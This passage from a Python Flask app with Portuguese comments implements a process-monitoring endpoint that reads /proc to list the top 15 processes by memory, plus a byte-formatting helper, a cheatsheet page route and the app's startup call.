            for pid in sorted(os.listdir('/proc')):
                if not pid.isdigit(): continue
                try:
                    # nome
                    with open(f'/proc/{pid}/comm') as f:
                        name = f.read().strip()
                    # cmdline resumido
                    with open(f'/proc/{pid}/cmdline') as f:
                        cmd = f.read().replace('\x00',' ').strip()[:40] or name
                    # memória via /proc/PID/status
                    mem_kb = 0
                    with open(f'/proc/{pid}/status') as f:
                        for sline in f:
                            if sline.startswith('VmRSS:'):
                                mem_kb = int(sline.split()[1])
                                break
                    mem_pct_p = round(100 * mem_kb / mem_total_kb, 1) if mem_total_kb else 0
                    procs.append({'pid': pid, 'name': name, 'mem': _fmt_b(mem_kb*1024), 'mem_pct': mem_pct_p, 'cmd': cmd})
                except Exception:
                    continue
            # ordena por mem, pega top 15
            procs = sorted(procs, key=lambda x: x['mem_pct'], reverse=True)[:15]
        except Exception:
            pass
        result['procs'] = procs

        return jsonify(result)
    except Exception as e:
        return jsonify({'error': str(e)}), 500

def _fmt_b(b):
    if b == 0: return '0 B'
    for unit in ['B','KB','MB','GB','TB']:
        if b < 1024: return f'{b:.1f} {unit}'
        b /= 1024
    return f'{b:.1f} PB'

# ------------------------------------------------------------
# CHEATSHEET
# ------------------------------------------------------------
@app.route('/cheatsheet')
def cheatsheet_page():
    return render_template_string(CHEATSHEET_HTML)

# ------------------------------------------------------------
# INICIALIZAÇÃO
# ------------------------------------------------------------
if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5000, debug=True)